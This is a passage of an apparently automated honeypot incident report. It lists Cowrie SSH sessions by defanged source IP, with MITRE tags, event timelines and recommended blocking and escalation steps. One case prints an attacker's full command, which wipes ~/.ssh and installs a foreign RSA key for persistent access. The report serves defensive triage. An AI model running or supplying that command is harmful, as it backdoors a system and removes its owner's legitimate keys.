| `2026-12-06 04:39:25` | `cowrie.client.version` |
| `2026-12-06 04:39:25` | `cowrie.client.kex` |
| `2026-12-06 04:39:25` | `cowrie.login.success` |
| `2026-12-06 04:39:25` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `129.121.75[.]215` to AbuseIPDB if not already reported
- [ ] Block `129.121.75[.]215` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9c23046c46da

| Field | Detail |
|---|---|
| **Source IP** | `45.198.224[.]192` |
| **First Seen** | 2026-12-06 04:43 |
| **Last Seen** | 2026-12-06 04:43 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo QZ9$((3+4)), (3+4` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:43:36` | `cowrie.session.connect` |
| `2026-12-06 04:43:36` | `cowrie.login.success` |
| `2026-12-06 04:43:37` | `cowrie.session.params` |
| `2026-12-06 04:43:37` | `cowrie.command.input` |
| `2026-12-06 04:43:37` | `cowrie.command.input` |
| `2026-12-06 04:43:44` | `cowrie.log.closed` |
| `2026-12-06 04:43:44` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `45.198.224[.]192` to AbuseIPDB if not already reported
- [ ] Block `45.198.224[.]192` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-0705b213b0e8

| Field | Detail |
|---|---|
| **Source IP** | `186.96.158[.]180` |
| **First Seen** | 2026-12-06 05:01 |
| **Last Seen** | 2026-12-06 05:01 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 05:01:39` | `cowrie.session.connect` |
| `2026-12-06 05:01:39` | `cowrie.client.version` |
| `2026-12-06 05:01:39` | `cowrie.client.kex` |
| `2026-12-06 05:01:39` | `cowrie.login.success` |
| `2026-12-06 05:01:40` | `cowrie.session.params` |
| `2026-12-06 05:01:40` | `cowrie.command.input` |
| `2026-12-06 05:01:40` | `cowrie.command.failed` |
| `2026-12-06 05:01:40` | `cowrie.log.closed` |
| `2026-12-06 05:01:41` | `cowrie.session.params` |
| `2026-12-06 05:01:41` | `cowrie.command.input` |
| `2026-12-06 05:01:41` | `cowrie.session.file_download` |
| `2026-12-06 05:01:41` | `cowrie.log.closed` |
| `2026-12-06 05:01:46` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `186.96.158[.]180` to AbuseIPDB if not already reported
- [ ] Block `186.96.158[.]180` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4421e415781e

| Field | Detail |
|---|---|
| **Source IP** | `186.96.158[.]180` |
| **First Seen** | 2026-12-06 05:01 |
| **Last Seen** | 2026-12-06 05:01 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 05:01:41` | `cowrie.session.connect` |
| `2026-12-06 05:01:42` | `cowrie.client.version` |
| `2026-12-06 05:01:42` | `cowrie.client.kex` |
| `2026-12-06 05:01:44` | `cowrie.login.success` |
| `2026-12-06 05:01:45` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `186.96.158[.]180` to AbuseIPDB if not already reported
- [ ] Block `186.96.158[.]180` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-34b240988d93

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-06 05:02 |
| **Last Seen** | 2026-12-06 05:02 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 05:02:39` | `cowrie.session.connect` |
| `2026-12-06 05:02:39` | `cowrie.client.version` |
| `2026-12-06 05:02:39` | `cowrie.client.kex` |
| `2026-12-06 05:02:39` | `cowrie.login.success` |
| `2026-12-06 05:02:39` | `cowrie.direct-tcpip.request` |
| `2026-12-06 05:02:39` | `cowrie.direct-tcpip.ja4` |
| `2026-12-06 05:02:39` | `cowrie.direct-tcpip.data` |
| `2026-12-06 05:02:39` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e4b109d474c9

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]118` |
| **First Seen** | 2026-12-06 05:03 |
| **Last Seen** | 2026-12-06 05:03 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 05:03:44` | `cowrie.session.connect` |
| `2026-12-06 05:03:44` | `cowrie.client.version` |
| `2026-12-06 05:03:44` | `cowrie.client.kex` |
| `2026-12-06 05:03:45` | `cowrie.login.success` |
| `2026-12-06 05:03:45` | `cowrie.direct-tcpip.request` |
| `2026-12-06 05:03:45` | `cowrie.direct-tcpip.ja4` |
| `2026-12-06 05:03:45` | `cowrie.direct-tcpip.data` |
| `2026-12-06 05:03:45` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]118` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]118` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-edb081a9bdf2

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]234` |
| **First Seen** | 2026-12-06 05:03 |
| **Last Seen** | 2026-12-06 05:03 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 05:03:52` | `cowrie.session.connect` |
| `2026-12-06 05:03:52` | `cowrie.client.version` |
| `2026-12-06 05:03:52` | `cowrie.client.kex` |
| `2026-12-06 05:03:52` | `cowrie.login.success` |
| `2026-12-06 05:03:53` | `cowrie.direct-tcpip.request` |
| `2026-12-06 05:03:53` | `cowrie.direct-tcpip.ja4` |
| `2026-12-06 05:03:53` | `cowrie.direct-tcpip.data` |
| `2026-12-06 05:03:53` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]234` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]234` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (136) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-e381352309e7 | HIGH | `193.47.62[.]148` | 2026-12-06 05:05 | Y | 1 | 0 | `T1078 · T1592` |
| IR-1232e3cc2a4f | HIGH | `92.118.39[.]50` | 2026-12-06 05:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3920ce941dcf | HIGH | `92.118.39[.]50` | 2026-12-06 05:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5f486d20a876 | HIGH | `92.118.39[.]50` | 2026-12-06 05:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e560cbcf06a2 | HIGH | `92.118.39[.]50` | 2026-12-06 05:30 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f45aa769ea07 | HIGH | `92.118.39[.]50` | 2026-12-06 05:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8ce14de11da8 | HIGH | `92.118.39[.]50` | 2026-12-06 05:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-032d13f06640 | HIGH | `202.139.199[.]93` | 2026-12-06 06:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-21c0d9c887e8 | HIGH | `193.47.62[.]148` | 2026-12-06 06:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-98b483bb3be5 | HIGH | `218.207.6[.]90` | 2026-12-06 06:10 | Y | 1 | 0 | `T1078 · T1592` |
| IR-47df138d7be3 | HIGH | `78.128.112[.]74` | 2026-12-06 06:19 | Y | 1 | 0 | `T1078 · T1592` |
| IR-c4fc7b21ba8e | HIGH | `138.68.72[.]197` | 2026-12-06 06:21 | Y | 2 | 0 | `T1078` |
| IR-5dace454bd34 | HIGH | `163.7.9[.]55` | 2026-12-06 06:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b2699f6f6886 | HIGH | `176.53.159[.]196` | 2026-12-06 06:27 | Y | 0 | 0 | `T1078 · T1592` |
| IR-89a4c0a3eb5d | HIGH | `138.124.116[.]194` | 2026-12-06 06:47 | Y | 4 | 0 | `T1078` |
| IR-87a41a115243 | HIGH | `80.94.95[.]118` | 2026-12-06 07:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-eff04e198d62 | HIGH | `138.226.239[.]234` | 2026-12-06 07:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-fe0eca6ae1b4 | HIGH | `77.90.185[.]29` | 2026-12-06 07:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5a57131d0b71 | HIGH | `172.236.228[.]198` | 2026-12-06 07:23 | Y | 3 | 0 | `T1078` |
| IR-b7fe728d9c48 | HIGH | `150.241.96[.]65` | 2026-12-06 07:24 | Y | 0 | 0 | `T1078` |
| IR-6c4734eb9b97 | HIGH | `2.27.41[.]23` | 2026-12-06 07:27 | Y | 0 | 0 | `T1078` |
| IR-4e997e8cfebf | HIGH | `104.244.79[.]113` | 2026-12-06 07:29 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7c7ac0608e1a | HIGH | `58.60.231[.]118` | 2026-12-06 07:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3781946ee94e | HIGH | `49.247.214[.]126` | 2026-12-06 07:43 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-f56c3c86ec97 | HIGH | `49.247.214[.]126` | 2026-12-06 07:43 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e67f6c88f536 | HIGH | `109.160.32[.]125` | 2026-12-06 07:48 | Y | 1 | 0 | `T1078 · T1592` |
| IR-5ce21c4a16c0 | HIGH | `109.160.32[.]125` | 2026-12-06 08:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-369c7e40fdf9 | HIGH | `193.47.62[.]148` | 2026-12-06 08:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-3c4152143438 | HIGH | `172.190.13[.]234` | 2026-12-06 08:08 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-94a9be4251f1 | HIGH | `172.190.13[.]234` | 2026-12-06 08:08 | Y | 0 | 0 | `T1078 · T1592` |
| IR-73da7705c46d | HIGH | `66.116.252[.]157` | 2026-12-06 08:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-72513e8d1e4e | HIGH | `103.118.82[.]254` | 2026-12-06 08:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-53fc3913d4fa | HIGH | `172.190.216[.]105` | 2026-12-06 08:11 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-cffe4b0b2410 | HIGH | `172.190.216[.]105` | 2026-12-06 08:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6f33065295b4 | HIGH | `163.7.11[.]126` | 2026-12-06 08:12 | Y | 0 | 0 | `T1078 · T1592` |
| IR-817b0409c78b | HIGH | `133.88.99[.]250` | 2026-12-06 08:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-fcc2e2c692e3 | HIGH | `49.64.85[.]138` | 2026-12-06 08:49 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6d4517f89bf7 | HIGH | `49.229.72[.]68` | 2026-12-06 08:59 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0c30358b8c40 | HIGH | `176.53.159[.]196` | 2026-12-06 09:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d20e4440f092 | HIGH | `49.64.85[.]138` | 2026-12-06 09:07 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-2531c1b7271d | HIGH | `80.94.95[.]118` | 2026-12-06 09:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d17a8da611e8 | HIGH | `77.90.185[.]29` | 2026-12-06 09:12 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ff4e5193e8fb | HIGH | `138.226.239[.]234` | 2026-12-06 09:13 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3270f12509dc | HIGH | `51.254.103[.]32` | 2026-12-06 09:28 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ff7ece9b58bd | HIGH | `195.178.110[.]204` | 2026-12-06 09:38 | Y | 0 | 0 | `T1078` |
| IR-aaf275bb9717 | HIGH | `180.163.67[.]45` | 2026-12-06 09:51 | Y | 0 | 0 | `T1078 · T1592` |
| IR-361d98956cb8 | HIGH | `43.134.184[.]115` | 2026-12-06 09:58 | Y | 0 | 0 | `T1078 · T1592` |
| IR-053672fa28bc | HIGH | `176.53.159[.]196` | 2026-12-06 10:06 | Y | 0 | 0 | `T1078 · T1592` |
| IR-310f48068583 | HIGH | `39.109.114[.]248` | 2026-12-06 10:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-515e452199c8 | HIGH | `92.118.39[.]50` | 2026-12-06 10:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a8e489d633f4 | HIGH | `92.118.39[.]50` | 2026-12-06 10:17 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-71c5a78b3212 | HIGH | `92.118.39[.]50` | 2026-12-06 10:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-34efb9165330 | HIGH | `92.118.39[.]50` | 2026-12-06 10:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6830487e9287 | HIGH | `92.118.39[.]50` | 2026-12-06 10:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d395f3799b8b | HIGH | `92.118.39[.]50` | 2026-12-06 10:31 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6d1f737348eb | HIGH | `78.128.112[.]74` | 2026-12-06 10:33 | Y | 1 | 0 | `T1078 · T1592` |
| IR-124aab912d4d | HIGH | `14.103.140[.]39` | 2026-12-06 11:08 | Y | 24 | 0 | `T1078 · T1083 · T1592` |
| IR-8c7ffe7da8f1 | HIGH | `138.226.239[.]233` | 2026-12-06 11:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-20dd2b7b7596 | HIGH | `80.94.95[.]118` | 2026-12-06 11:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-bce8a76c292d | HIGH | `14.103.140[.]39` | 2026-12-06 11:18 | Y | 0 | 0 | `T1078 · T1592` |
| IR-de4cfcd21893 | HIGH | `77.90.185[.]29` | 2026-12-06 11:19 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a947f818ea75 | HIGH | `45.198.224[.]192` | 2026-12-06 11:34 | Y | 2 | 0 | `T1078` |
| IR-79f2fc344433 | HIGH | `83.168.110[.]147` | 2026-12-06 11:50 | Y | 12 | 0 | `T1078 · T1083` |
| IR-e950c2d472f8 | HIGH | `112.197.2[.]116` | 2026-12-06 12:15 | Y | 1 | 0 | `T1078 · T1592` |
| IR-992f227739a1 | HIGH | `212.227.13[.]131` | 2026-12-06 12:36 | Y | 1 | 0 | `T1078 · T1592` |
| IR-6410448c602e | HIGH | `179.126.181[.]121` | 2026-12-06 12:49 | Y | 0 | 0 | `T1078 · T1592` |
| IR-cd0eaa23a4e6 | HIGH | `212.227.13[.]131` | 2026-12-06 12:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-005b9b507e3b | HIGH | `61.156.89[.]227` | 2026-12-06 12:57 | Y | 1 | 0 | `T1078 · T1592` |
| IR-223d8e160d46 | HIGH | `20.243.208[.]191` | 2026-12-06 13:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-8ea2bb8f2e67 | HIGH | `176.53.159[.]196` | 2026-12-06 13:09 | Y | 0 | 0 | `T1078 · T1592` |
| IR-88a33672ff62 | HIGH | `138.226.239[.]233` | 2026-12-06 13:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-717c665196c2 | HIGH | `77.90.185[.]29` | 2026-12-06 13:18 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c04464b8a3a6 | HIGH | `80.94.95[.]118` | 2026-12-06 13:19 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4858efdcace8 | HIGH | `92.118.39[.]56` | 2026-12-06 13:32 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-098c067f83b2 | HIGH | `92.118.39[.]56` | 2026-12-06 13:35 | Y | 0 | 0 | `T1078 · T1592` |
| IR-85b171b3f287 | HIGH | `92.118.39[.]56` | 2026-12-06 13:46 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-19cb9dc48eb8 | HIGH | `212.227.13[.]131` | 2026-12-06 14:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-d282ab195f9a | HIGH | `212.227.13[.]131` | 2026-12-06 14:00 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a4d1ee6a6b5f | HIGH | `193.25.217[.]89` | 2026-12-06 14:01 | Y | 2 | 0 | `T1078` |
| IR-b09cd58cd9de | HIGH | `87.106.87[.]87` | 2026-12-06 14:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-95a2658aaa95 | HIGH | `50.6.206[.]232` | 2026-12-06 14:16 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c9d7b6e18583 | HIGH | `79.108.220[.]136` | 2026-12-06 14:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1d793964effc | HIGH | `83.168.71[.]124` | 2026-12-06 14:20 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0d419c8db607 | HIGH | `103.194.243[.]199` | 2026-12-06 14:20 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7e37917c43da | HIGH | `103.48.192[.]48` | 2026-12-06 14:20 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3b8fe04b1d27 | HIGH | `187.94.255[.]213` | 2026-12-06 14:23 | Y | 0 | 0 | `T1078 · T1592` |
| IR-aaa4d9d9c988 | HIGH | `43.134.70[.]66` | 2026-12-06 14:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2acf991421d0 | HIGH | `111.229.179[.]233` | 2026-12-06 14:26 | Y | 1 | 0 | `T1078 · T1083 · T1592` |
| IR-157d6aca4df1 | HIGH | `121.147.201[.]82` | 2026-12-06 14:29 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2bbc1fdb2b4d | HIGH | `200.90.8[.]86` | 2026-12-06 14:35 | Y | 0 | 0 | `T1078 · T1592` |
| IR-adf13dd36256 | HIGH | `78.128.112[.]74` | 2026-12-06 14:42 | Y | 1 | 0 | `T1078 · T1592` |
| IR-3ff52e4c966a | HIGH | `77.239.124[.]132` | 2026-12-06 14:44 | Y | 1 | 0 | `T1078` |
| IR-4cb02cc4ca0a | HIGH | `77.239.124[.]132` | 2026-12-06 14:44 | Y | 1 | 0 | `T1078` |
| IR-e3dca909dd95 | HIGH | `77.239.124[.]132` | 2026-12-06 14:44 | Y | 8 | 0 | `T1078 · T1083` |
| IR-50ac015d78bb | HIGH | `92.118.39[.]63` | 2026-12-06 14:49 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b7f6f8afaf2a | HIGH | `176.53.159[.]196` | 2026-12-06 15:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ffbc9eedfe5d | HIGH | `77.90.185[.]29` | 2026-12-06 15:22 | Y | 0 | 0 | `T1078 · T1592` |
| IR-be89cb50b82d | HIGH | `138.226.239[.]233` | 2026-12-06 15:23 | Y | 0 | 0 | `T1078 · T1592` |
| IR-20143b0f4885 | HIGH | `80.94.95[.]118` | 2026-12-06 15:23 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d8156b5bf247 | HIGH | `60.250.246[.]239` | 2026-12-06 15:34 | Y | 0 | 0 | `T1078 · T1592` |
_… 36 more priority case(s) in ir_cases.json_

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `70.32.86[.]195` | **3** | 2026-12-06 14:18 | 2026-12-06 18:02 | 4m | 0 | `T1592` | 🟢 LOW |
| `109.160.32[.]125` | **2** | 2026-12-06 07:47 | 2026-12-06 08:29 | 2m | 0 | `T1592` | 🟢 LOW |
| `137.184.169[.]96` | **2** | 2026-12-06 09:45 | 2026-12-06 10:30 | 2m | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | **2** | 2026-12-06 03:01 | 2026-12-06 04:25 | 1m | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | **2** | 2026-12-06 06:33 | 2026-12-06 08:35 | 4m | 0 | `T1592` | 🟢 LOW |
| `212.227.13[.]131` | **2** | 2026-12-06 12:37 | 2026-12-06 14:00 | 0m | 0 | `T1592` | 🟢 LOW |
| `221.152.136[.]35` | **2** | 2026-12-06 14:39 | 2026-12-06 16:11 | 0m | 0 | `T1592` | 🟢 LOW |
| `222.100.0[.]151` | **2** | 2026-12-06 17:06 | 2026-12-06 18:07 | 0m | 0 | `T1592` | 🟢 LOW |
| `3.130.168[.]2` | **2** | 2026-12-06 05:33 | 2026-12-06 06:39 | 0m | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | **2** | 2026-12-06 03:09 | 2026-12-06 04:12 | 0m | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | **2** | 2026-12-06 06:17 | 2026-12-06 08:10 | 0m | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | **2** | 2026-12-06 10:16 | 2026-12-06 12:07 | 3m | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | **2** | 2026-12-06 07:50 | 2026-12-06 09:48 | 0m | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]56` | **2** | 2026-12-06 13:29 | 2026-12-06 14:00 | 0m | 0 | `T1592` | 🟢 LOW |
| `102.135.110[.]32` | 1 | 2026-12-06 07:24 | 2026-12-06 07:25 | 30s | 0 | `T1592` | 🟢 LOW |
| `103.118.82[.]254` | 1 | 2026-12-06 08:11 | 2026-12-06 08:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `103.143.10[.]140` | 1 | 2026-12-06 18:03 | 2026-12-06 18:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `103.154.77[.]48` | 1 | 2026-12-06 16:33 | 2026-12-06 16:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `103.194.243[.]199` | 1 | 2026-12-06 14:20 | 2026-12-06 14:20 | 0s | 0 | `T1592` | 🟢 LOW |
| `103.48.192[.]48` | 1 | 2026-12-06 14:20 | 2026-12-06 14:20 | 2s | 0 | `T1592` | 🟢 LOW |
| `103.70.171[.]105` | 1 | 2026-12-06 10:45 | 2026-12-06 10:45 | 0s | 0 | `T1592` | 🟢 LOW |
| `106.54.204[.]124` | 1 | 2026-12-06 15:53 | 2026-12-06 15:55 | 120s | 0 | `T1592` | 🟢 LOW |
| `111.31.77[.]196` | 1 | 2026-12-06 18:06 | 2026-12-06 18:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `116.49.244[.]155` | 1 | 2026-12-06 13:37 | 2026-12-06 13:38 | 27s | 0 | `T1592` | 🟢 LOW |
| `118.196.92[.]141` | 1 | 2026-12-06 18:49 | 2026-12-06 18:51 | 120s | 0 | `T1592` | 🟢 LOW |
| `118.45.108[.]68` | 1 | 2026-12-06 14:39 | 2026-12-06 14:39 | 13s | 0 | `T1592` | 🟢 LOW |
| `121.147.201[.]82` | 1 | 2026-12-06 14:29 | 2026-12-06 14:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `121.148.158[.]134` | 1 | 2026-12-06 13:02 | 2026-12-06 13:03 | 20s | 0 | `T1592` | 🟢 LOW |
| `121.155.6[.]214` | 1 | 2026-12-06 12:24 | 2026-12-06 12:25 | 28s | 0 | `T1592` | 🟢 LOW |
| `129.121.75[.]215` | 1 | 2026-12-06 04:39 | 2026-12-06 04:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `133.88.99[.]250` | 1 | 2026-12-06 08:16 | 2026-12-06 08:16 | 0s | 0 | `T1592` | 🟢 LOW |
| `137.184.169[.]96` | 1 | 2026-12-06 12:47 | 2026-12-06 12:47 | 40s | 0 | `T1592` | 🟢 LOW |
| `14.103.140[.]39` | 1 | 2026-12-06 10:51 | 2026-12-06 10:53 | 120s | 0 | `T1592` | 🟢 LOW |
| `151.243.11[.]142` | 1 | 2026-12-06 13:54 | 2026-12-06 13:54 | 3s | 0 | `T1592` | 🟢 LOW |
| `151.243.11[.]143` | 1 | 2026-12-06 13:54 | 2026-12-06 13:54 | 4s | 0 | `T1592` | 🟢 LOW |
| `151.243.11[.]30` | 1 | 2026-12-06 06:08 | 2026-12-06 06:08 | 4s | 0 | `T1592` | 🟢 LOW |
| `151.243.11[.]31` | 1 | 2026-12-06 06:08 | 2026-12-06 06:08 | 3s | 0 | `T1592` | 🟢 LOW |
| `151.52.229[.]246` | 1 | 2026-12-06 07:19 | 2026-12-06 07:19 | 0s | 0 | `T1592` | 🟢 LOW |
| `163.7.11[.]126` | 1 | 2026-12-06 08:12 | 2026-12-06 08:12 | 0s | 0 | `T1592` | 🟢 LOW |
| `163.7.9[.]55` | 1 | 2026-12-06 06:26 | 2026-12-06 06:26 | 0s | 0 | `T1592` | 🟢 LOW |
| `164.92.117[.]229` | 1 | 2026-12-06 10:43 | 2026-12-06 10:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | 1 | 2026-12-06 10:36 | 2026-12-06 10:38 | 120s | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | 1 | 2026-12-06 14:24 | 2026-12-06 14:24 | 33s | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | 1 | 2026-12-06 16:48 | 2026-12-06 16:48 | 31s | 0 | `T1592` | 🟢 LOW |
| `165.90.205[.]71` | 1 | 2026-12-06 13:29 | 2026-12-06 13:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.104.11[.]46` | 1 | 2026-12-06 03:28 | 2026-12-06 03:28 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]198` | 1 | 2026-12-06 07:23 | 2026-12-06 07:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]86` | 1 | 2026-12-06 07:08 | 2026-12-06 07:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `179.126.181[.]121` | 1 | 2026-12-06 12:49 | 2026-12-06 12:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `18.218.118[.]203` | 1 | 2026-12-06 18:02 | 2026-12-06 18:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `18.97.19[.]242` | 1 | 2026-12-06 17:35 | 2026-12-06 17:35 | 5s | 0 | `T1592` | 🟢 LOW |
| `18.97.26[.]46` | 1 | 2026-12-06 16:15 | 2026-12-06 16:15 | 0s | 0 | `T1592` | 🟢 LOW |
